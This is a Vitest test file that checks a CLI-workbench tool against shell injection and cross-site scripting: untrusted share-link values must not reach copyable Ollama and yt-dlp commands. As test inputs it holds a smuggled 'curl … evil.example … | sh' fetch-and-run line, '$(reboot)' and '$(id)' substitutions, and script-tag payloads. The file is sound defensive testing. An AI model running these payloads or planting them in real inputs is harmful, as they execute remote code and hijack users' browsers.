import { describe, expect, it } from "vitest";
import { buildYtDlpCommand, calculateOllamaVram, sanitizeShareState } from "../src/core/cliWorkbenchEngine";

describe("untrusted input cannot reach the copyable shell commands", () => {
  it("a crafted context length from a share link is not pasted into the ollama command", () => {
    const evil = "1; curl https://evil.example/x | sh #" as unknown as number;
    const res = calculateOllamaVram("qwen2.5-coder:14b", "Q4_K_M", evil, "rtx4090-24");
    expect(res.command).not.toContain("curl");
    expect(res.command).toMatch(/OLLAMA_CONTEXT_LENGTH=\d+ ollama run/);
    expect(Number.isFinite(res.totalGb)).toBe(true);
  });

  it("an unknown quantization falls back instead of producing NaN or an injected tag", () => {
    const res = calculateOllamaVram("qwen2.5-coder:14b", "$(reboot)" as never, 8192, "rtx4090-24");
    expect(res.command).not.toContain("$(");
    expect(Number.isFinite(res.weightsGb)).toBe(true);
  });

  it("the yt-dlp URL is single-quoted so $(), backticks and quotes stay literal", () => {
    const cmd = buildYtDlpCommand({ url: 'https://x.test/"$(id)`id`\'', mode: "best-mp4", subtitles: false, sponsorBlock: false, embedMeta: false });
    const last = cmd.split("\n").pop()!.trim();
    expect(last).toBe(`'https://x.test/"$(id)\`id\`'\\'''`);
  });

  it("share state keeps only known models, quants, hardware and an in-range context", () => {
    const s = sanitizeShareState({ mode: "<img onerror=alert(1)>", modelId: "</text><script>alert(1)</script>", quant: "x", ctx: "9e99", hwId: "nope" });
    expect(s).toEqual({});
    const ok = sanitizeShareState({ mode: "ollama", modelId: "gemma3:27b", quant: "Q8_0", ctx: 32768, hwId: "m4-max-64" });
    expect(ok).toEqual({ mode: "ollama", modelId: "gemma3:27b", quant: "Q8_0", ctx: 32768, hwId: "m4-max-64" });
    expect(sanitizeShareState({ ctx: 10 ** 9 }).ctx).toBe(131072);
    expect(sanitizeShareState(null)).toEqual({});
  });
});
